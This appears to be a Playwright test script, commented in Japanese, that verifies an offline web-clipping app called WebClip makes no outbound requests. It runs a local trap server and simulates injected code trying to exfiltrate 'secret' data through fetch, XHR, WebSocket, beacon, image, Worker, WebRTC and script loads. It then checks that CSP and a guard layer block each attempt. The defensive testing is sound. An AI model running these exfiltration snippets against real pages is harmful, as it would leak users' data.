// 通信監視テスト（Playwright Chromium）：WebClip が端末の外へ通信しないことを確かめます。
//   node tests/network.test.js
// - 罠サーバー（別オリジン 127.0.0.1:8768）と、ブラウザが出したすべての要求を記録する。
// - 通常操作（取込・閲覧・メール・クリップボード・書き出し・保存データ画面）で外部への要求が 0 件。
// - 送信の試み（fetch・XHR・WebSocket・EventSource・ビーコン・画像・Worker・WebRTC・window.open・リンクのプログラム操作）がすべて止まる。
// - CSP だけ／SecurityGuard だけでも、それぞれの担当分を止める（2 層の防御）。
// - オフライン（Service Worker）とファイル（file://）でも動く。
// テストデータは架空のものだけを使います。
'use strict';
const http = require('http');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { chromium } = require('playwright');

const ROOT = path.join(__dirname, '..');
const FIX = path.join(__dirname, 'fixtures');
const APP_PORT = 8775, TRAP_PORT = 8768;   // mail_html.eml の外部画像は 127.0.0.1:8768 を指している
const ORIGIN = `http://127.0.0.1:${APP_PORT}`, APP = ORIGIN + '/WebClip.html', TRAP = `http://127.0.0.1:${TRAP_PORT}`;

let pass = 0, fail = 0;
function ok(name, cond, extra) {
  cond ? pass++ : fail++;
  console.log(`${cond ? 'PASS' : 'FAIL'}  ${name}${!cond && extra !== undefined ? '  → ' + String(extra).slice(0, 400) : ''}`);
}
const types = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
// mode: 'normal' / 'csp-only'（SecurityGuard を外す）/ 'guard-only'（CSP を外す）
let mode = 'normal';
const appReqs = [];   // アプリのサーバー（GitHub Pages に相当）が受け取った要求
const appSrv = http.createServer((req, res) => {
  appReqs.push(req.url);
  let p = path.join(ROOT, decodeURIComponent(new URL(req.url, 'http://x').pathname));
  if (p.endsWith(path.sep)) p = path.join(p, 'index.html');
  if (!p.startsWith(ROOT) || !fs.existsSync(p) || fs.statSync(p).isDirectory()) { res.writeHead(404); res.end(); return; }
  let body = fs.readFileSync(p);
  if (p.endsWith('WebClip.html') && mode !== 'normal') {
    let t = body.toString('utf8');
    // ガードの中身を空にする（ハッシュが合わなくなり、そのスクリプトは CSP で実行されない）／CSP の meta を消す
    if (mode === 'csp-only') t = t.replace(/\/\*GUARD-START\*\/[\s\S]*?\/\*GUARD-END\*\//, '/*GUARD-START*//*GUARD-END*/');
    if (mode === 'guard-only') t = t.replace(/<meta http-equiv="Content-Security-Policy" content="[^"]*">\n/, '');
    body = Buffer.from(t, 'utf8');
  }
  res.writeHead(200, { 'Content-Type': types[path.extname(p)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
  res.end(body);
});
const trapHits = [];
const trapSrv = http.createServer((req, res) => {
  trapHits.push(req.method + ' ' + req.url);
  res.writeHead(200, { 'Content-Type': 'image/gif', 'Access-Control-Allow-Origin': '*' });
  res.end(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
});
// WebSocket の接続も記録する
trapSrv.on('upgrade', (req, sock) => { trapHits.push('UPGRADE ' + req.url); sock.destroy(); });

async function pasteInto(page, sel, data) {
  await page.evaluate(([s, d]) => {
    const dt = new DataTransfer();
    for (const k in d) dt.setData(k, d[k]);
    document.querySelector(s).dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
  }, [sel, data]);
}
// ページの中から外へ送ろうとする（攻撃者のコードが紛れ込んだ想定）
const ATTEMPTS = {
  fetch: t => fetch(t + '/fetch?d=secret').then(() => 'sent', () => 'blocked'),
  xhr: t => new Promise(r => { try { const x = new XMLHttpRequest(); x.open('POST', t + '/xhr'); x.onload = () => r('sent'); x.onerror = () => r('blocked'); x.send('secret'); } catch (e) { r('blocked'); } }),
  websocket: t => new Promise(r => { try { const w = new WebSocket(t.replace('http', 'ws') + '/ws'); w.onopen = () => r('sent'); w.onerror = () => r('blocked'); setTimeout(() => r('blocked'), 1500); } catch (e) { r('blocked'); } }),
  eventsource: t => new Promise(r => { try { const s = new EventSource(t + '/es'); s.onopen = () => r('sent'); s.onerror = () => { s.close(); r('blocked'); }; setTimeout(() => r('blocked'), 1500); } catch (e) { r('blocked'); } }),
  beacon: t => { try { return navigator.sendBeacon(t + '/beacon', 'secret') ? 'queued' : 'blocked'; } catch (e) { return 'blocked'; } },
  image: t => new Promise(r => { const i = new Image(); i.onload = () => r('sent'); i.onerror = () => r('blocked'); i.src = t + '/img?d=secret'; setTimeout(() => r('blocked'), 1500); }),
  css: t => new Promise(r => { const d = document.createElement('div'); d.style.backgroundImage = 'url(' + t + '/css)'; d.style.width = d.style.height = '10px'; document.body.appendChild(d); setTimeout(() => { d.remove(); r('done'); }, 800); }),
  worker: t => { try { new Worker(t + '/worker.js'); return 'sent'; } catch (e) { return 'blocked'; } },
  webrtc: t => { try { const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + new URL(t).port }] }); pc.createDataChannel('x'); pc.createOffer().then(o => pc.setLocalDescription(o)); return 'created'; } catch (e) { return 'blocked'; } },
  // Playwright の evaluate は「利用者の操作あり」として実行されるため、その一時的な権限が切れる 5 秒後に試す
  open: t => new Promise(r => setTimeout(() => { let w = null; try { w = window.open(t + '/open?d=secret'); } catch (e) {} r(navigator.userActivation && navigator.userActivation.isActive ? 'activation-still-active' : w ? 'opened' : 'blocked'); }, 5500)),
  linkClick: t => new Promise(r => setTimeout(() => { const a = document.createElement('a'); a.href = t + '/link?d=secret'; a.target = '_blank'; document.body.appendChild(a); a.click(); a.remove(); r('clicked'); }, 300)),
  script: t => new Promise(r => { const s = document.createElement('script'); s.src = t + '/x.js'; s.onload = () => r('sent'); s.onerror = () => r('blocked'); document.head.appendChild(s); setTimeout(() => r('blocked'), 1500); }),
};
async function attempt(page, names) {
  const out = {};
  for (const n of names) out[n] = await page.evaluate(`(${ATTEMPTS[n].toString()})(${JSON.stringify(TRAP)})`).catch(e => 'error ' + e.message);
  await page.waitForTimeout(1500);
  return out;
}

(async () => {
  await new Promise(r => appSrv.listen(APP_PORT, '127.0.0.1', r));
  await new Promise(r => trapSrv.listen(TRAP_PORT, '127.0.0.1', r));
  const browser = await chromium.launch({ env: Object.assign({}, process.env, { LANG: 'C.UTF-8', LC_ALL: 'C.UTF-8' }) });
  const errors = [];

  // ---- 1. 通常操作 ----
  const ctx = await browser.newContext({ acceptDownloads: true, timezoneId: 'Asia/Tokyo' });
  await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: ORIGIN });
  const external = [];
  ctx.on('request', r => { const u = r.url(); if (!u.startsWith(ORIGIN) && !/^(data|blob|about|file|chrome-extension):/.test(u)) external.push(r.method() + ' ' + u); });
  const pg = await ctx.newPage();
  pg.on('pageerror', e => errors.push(e.message));
  const dialogs = [];
  pg.on('dialog', d => { dialogs.push(d.message()); d.dismiss().catch(() => {}); });
  if (process.env.NET_DEBUG) pg.on('console', m => console.log('  [console]', m.type(), m.text().slice(0, 300), JSON.stringify(m.location())));
  await pg.goto(APP);
  await pg.waitForFunction(() => document.querySelector('#count').textContent !== '');
  ok('N1 SecurityGuard が有効（書き換え不可）', await pg.evaluate(() => { const f = window.fetch; try { window.fetch = null; } catch (e) {} return !!window.__wcGuard && window.fetch === f && Object.getOwnPropertyDescriptor(window, 'fetch').writable === false; }));
  // 外部画像・追跡用の画像・外部リンクを含む記事を貼り付けて保存・閲覧
  await pg.click('#btnImport');
  await pasteInto(pg, '#pasteBox', { 'text/html': `<h1>架空の記事</h1><p>本文。<a href="${TRAP}/article-link">外部リンク</a></p><img src="${TRAP}/photo.png" alt="写真"><img src="${TRAP}/pixel.gif" width="1" height="1">` +
    `<p style="background:url(${TRAP}/bg.png)">背景</p><iframe src="${TRAP}/frame"></iframe><link rel="stylesheet" href="${TRAP}/x.css"><script src="${TRAP}/x.js"></script>`, 'text/plain': '架空の記事' });
  await pg.waitForSelector('#pvBody');
  await pg.fill('#pUrl', TRAP + '/source-page');
  await pg.click('#iSave');
  await pg.waitForSelector('.rd h1.ttl');
  // メール（外部画像入りの HTML メール）
  await pg.click('#btnImport');
  await pg.setInputFiles('#mailIn', path.join(FIX, 'mail_html.eml'));
  await pg.waitForSelector('#pFrom');
  await pg.click('#iSave');
  await pg.waitForSelector('.rd .mailHead');
  // クリップボード（自動取込）
  await pg.click('.tab[data-tab="cb"]');
  await pg.click('#cbAuto');
  await pg.evaluate(t => navigator.clipboard.writeText(t), TRAP + '/copied-url');
  await pg.waitForTimeout(900);
  await pg.evaluate(() => window.dispatchEvent(new Event('focus')));
  await pg.waitForFunction(() => document.querySelector('#tabNcb').textContent === '1');
  await pg.click('#list li');
  await pg.waitForSelector('.rd .cbBody');
  // 書き出し（.md・.html）と保存データ画面
  await pg.click('.tab[data-tab="mail"]');
  await pg.click('#list li');
  await pg.waitForSelector('.rd .mailHead');
  const [dl] = await Promise.all([pg.waitForEvent('download'), pg.click('[data-act="html"]')]);
  const exported = path.join(os.tmpdir(), 'webclip_net_export.html');
  await dl.saveAs(exported);
  const [dlMd] = await Promise.all([pg.waitForEvent('download'), pg.click('[data-act="md"]')]);
  const md = fs.readFileSync(await dlMd.path(), 'utf8');
  await pg.click('#btnBackup');
  await pg.click('#bStored');
  await pg.waitForSelector('#sdClose');
  const storedText = await pg.textContent('#modal');
  await pg.click('#sdClose');
  await pg.waitForTimeout(800);
  ok('N2 通常操作で外部への要求が 0 件（ブラウザの記録）', external.length === 0, external.join(' / '));
  ok('N3 通常操作で罠サーバーへのアクセスが 0 件', trapHits.length === 0, trapHits.join(' / '));
  // 架空メールの本文には onclick が入っている。取り込み時の解析で CSP が「インラインのイベント処理」として報告する（実行はされない）。
  const blockedNormal = await pg.evaluate(() => window.__wcGuard.blocked());
  ok('N4 通常操作で SecurityGuard・CSP が止めた通信は 0 件（そもそも通信しようとしない）', blockedNormal.every(e => e.api === 'csp:script-src-attr'), JSON.stringify(blockedNormal));
  await pg.click('#rdBody p:has(a.imgPh)');
  await pg.waitForTimeout(300);
  ok('N4b メール本文の onclick は取り除かれ、押しても実行されない', blockedNormal.length >= 1 && dialogs.length === 0 && await pg.evaluate(() => !document.querySelector('#rdBody [onclick]')), JSON.stringify(dialogs));
  ok('N5 保存データ画面に区分と保存先の一覧', storedText.includes('A（完全オフライン）') && storedText.includes('IndexedDB') && storedText.includes('localStorage') && storedText.includes('キャッシュ'));
  ok('N6 メールの .md は外部画像をリンクにする（開封確認の画像を読み込ませない）', !/!\[[^\]]*\]\(http/.test(md) && md.includes(`[画像（未保存）](${TRAP}/nocors/r.png)`.replace(TRAP, 'http://127.0.0.1:8768')), md.slice(0, 600));
  // 書き出した .html をブラウザで開いても外部を読まない
  const ex = await ctx.newPage();
  await ex.goto('file://' + exported);
  await ex.waitForTimeout(1000);
  const exImgs = await ex.$$eval('img', l => l.map(i => (i.src.startsWith('data:') ? 'data' : i.src) + ':' + i.naturalWidth));
  ok('N7 書き出した .html を開いても外部の画像を読み込まない（埋め込み画像は表示・外部画像はリンク）', trapHits.length === 0 && external.length === 0 && exImgs.length === 1 && /^data:[1-9]/.test(exImgs[0]) &&
    await ex.$$eval('a.imgPh', l => l.length) === 1 && await ex.evaluate(() => document.querySelector('meta[http-equiv="Content-Security-Policy"]').content.includes("img-src data:")), trapHits.join(' / ') + ' ' + external.join(' / ') + ' ' + exImgs.join(','));
  await ex.close();
  // 利用者がリンクを押したときだけ開く
  await pg.click('.tab[data-tab="web"]');
  await pg.click('#list li');
  await pg.waitForSelector('#rdBody a[href$="/article-link"]');
  const [tab] = await Promise.all([ctx.waitForEvent('page'), pg.click('#rdBody a[href$="/article-link"]')]);
  await tab.waitForLoadState().catch(() => {});
  ok('N8 利用者がリンクを押したときは外部ページを開く（明示操作）', trapHits.some(h => h.includes('/article-link')) && !trapHits.some(h => /photo|pixel|bg\.png|frame|x\.css|x\.js/.test(h)), trapHits.join(' / '));
  await tab.close();
  trapHits.length = 0; external.length = 0;

  // ---- 2. 送信の試み（両方の層あり） ----
  const ALL = Object.keys(ATTEMPTS);
  const r1 = await attempt(pg, ALL);
  ok('N9 送信の試みがすべて止まる（罠サーバー 0 件）', trapHits.length === 0, trapHits.join(' / ') + ' ' + JSON.stringify(r1));
  ok('N10 各 API が拒否を返す', ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'image', 'worker', 'webrtc', 'open', 'script'].every(k => r1[k] === 'blocked'), JSON.stringify(r1));
  const log = await pg.evaluate(() => window.__wcGuard.blocked().map(e => e.api));
  ok('N11 止めた記録はメモリに残る（CSP 違反を含む）', ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'sendBeacon', 'Worker', 'RTCPeerConnection', 'window.open', 'link'].every(a => log.includes(a)) && log.some(a => a.startsWith('csp:img-src')), JSON.stringify(log));
  await ctx.close();
  trapHits.length = 0;

  // ---- 3. CSP だけ（SecurityGuard を外す） ----
  mode = 'csp-only';
  const c2 = await browser.newContext();
  const p2 = await c2.newPage();
  await p2.goto(APP);
  await p2.waitForFunction(() => document.querySelector('#count').textContent !== '');
  ok('N12 （CSP だけ）ガードが動いていない状態でアプリは動く', await p2.evaluate(() => !window.__wcGuard));
  const CSP_COVERS = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'image', 'css', 'worker', 'script'];
  const r2 = await attempt(p2, CSP_COVERS);
  ok('N13 （CSP だけ）通信・画像・CSS・Worker・外部スクリプトを止める', trapHits.length === 0, trapHits.join(' / ') + ' ' + JSON.stringify(r2));
  await c2.close();
  trapHits.length = 0;

  // ---- 4. SecurityGuard だけ（CSP を外す） ----
  mode = 'guard-only';
  const c3 = await browser.newContext();
  const p3 = await c3.newPage();
  await p3.goto(APP);
  await p3.waitForFunction(() => document.querySelector('#count').textContent !== '');
  ok('N14 （ガードだけ）CSP の meta がない状態で動く', await p3.evaluate(() => !document.querySelector('meta[http-equiv="Content-Security-Policy"]') && !!window.__wcGuard));
  const GUARD_COVERS = ['fetch', 'xhr', 'websocket', 'eventsource', 'beacon', 'worker', 'webrtc', 'open', 'linkClick'];
  const r3 = await attempt(p3, GUARD_COVERS);
  ok('N15 （ガードだけ）通信 API・WebRTC・window.open・プログラムからのリンク操作を止める', trapHits.length === 0, trapHits.join(' / ') + ' ' + JSON.stringify(r3));
  await c3.close();
  mode = 'normal';
  trapHits.length = 0;

  // ---- 5. オフライン ----
  const c4 = await browser.newContext();
  const p4 = await c4.newPage();
  await p4.goto(APP);
  await p4.evaluate(() => navigator.serviceWorker.ready);
  await p4.reload();
  await p4.waitForFunction(() => !!navigator.serviceWorker.controller);
  const sw = c4.serviceWorkers()[0];
  const swRes = sw ? await sw.evaluate(async t => {
    const other = await fetch(t + '/from-sw').then(() => 'sent', () => 'blocked');
    const same = await fetch('./manifest.webmanifest').then(r => 'ok ' + r.status, e => 'error ' + e.message);
    return { other, same, guard: !!self.__wcGuard, n: self.__wcGuard ? self.__wcGuard.count() : -1 };
  }, TRAP) : null;
  // 共有メニュー（share_target は GET）：受け取った文字が URL のクエリに入る。公開サーバーへは送らない
  appReqs.length = 0;
  await p4.goto(APP + '?title=' + encodeURIComponent('架空の共有') + '&text=' + encodeURIComponent('SECRET-SHARE-TEXT 社外秘の架空メモ') + '&url=' + encodeURIComponent('https://example.com/kakuu'));
  await p4.waitForSelector('#pTitle');
  const shareTitle = await p4.inputValue('#pTitle');
  ok('N16a 共有メニューで受け取った文字を公開サーバーへ送らない（Service Worker がクエリを外して取得）',
    shareTitle === '架空の共有' && appReqs.length >= 1 && !appReqs.some(u => u.includes('?') || u.includes('SECRET')), appReqs.join(' / ') + ' title=' + shareTitle);
  await p4.goto(APP);
  await p4.waitForFunction(() => document.querySelector('#count').textContent !== '');
  await c4.setOffline(true);
  await p4.reload();
  await p4.waitForFunction(() => document.querySelector('#count').textContent !== '');
  await p4.click('#btnImport');
  await pasteInto(p4, '#pasteBox', { 'text/plain': 'オフラインで保存する架空のメモ' });
  await p4.waitForSelector('#pTitle');
  await p4.click('#iSave');
  await p4.waitForSelector('.rd h1.ttl');
  ok('N16 オフラインで起動・取込・保存・閲覧ができる', (await p4.textContent('.rd h1.ttl')) === 'オフラインで保存する架空のメモ');
  ok('N17 Service Worker 内の SecurityGuard が他オリジンへの fetch を止める（自分のファイルは読める）',
    !!swRes && swRes.other === 'blocked' && /^ok /.test(swRes.same) && swRes.guard && swRes.n >= 1 && !trapHits.some(h => h.includes('from-sw')), JSON.stringify(swRes) + ' ' + trapHits.join(' / '));
  await c4.close();

  // ---- 6. ファイル（file://）で開く：外部への要求をすべて失敗させても動く ----
  const c5 = await browser.newContext();
  const ext5 = [];
  await c5.route('**/*', r => { const u = r.request().url(); if (u.startsWith('file:') || u.startsWith('data:')) return r.continue(); ext5.push(u); return r.abort(); });
  const p5 = await c5.newPage();
  p5.on('pageerror', e => errors.push('file: ' + e.message));
  await p5.goto('file://' + path.join(ROOT, 'WebClip.html'));
  await p5.waitForFunction(() => document.querySelector('#count').textContent !== '');
  await p5.click('#btnImport');
  await pasteInto(p5, '#pasteBox', { 'text/plain': 'ファイルで開いたときの架空のメモ' });
  await p5.waitForSelector('#pTitle');
  await p5.click('#iSave');
  await p5.waitForSelector('.rd h1.ttl');
  ok('N18 file:// で動き、外部への要求は 0 件', ext5.length === 0 && (await p5.textContent('.rd h1.ttl')) === 'ファイルで開いたときの架空のメモ', ext5.join(' / '));
  await c5.close();

  ok('N19 ページエラーなし', errors.length === 0, errors.join(' / '));
  await browser.close(); appSrv.close(); trapSrv.close();
  console.log(`\n${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
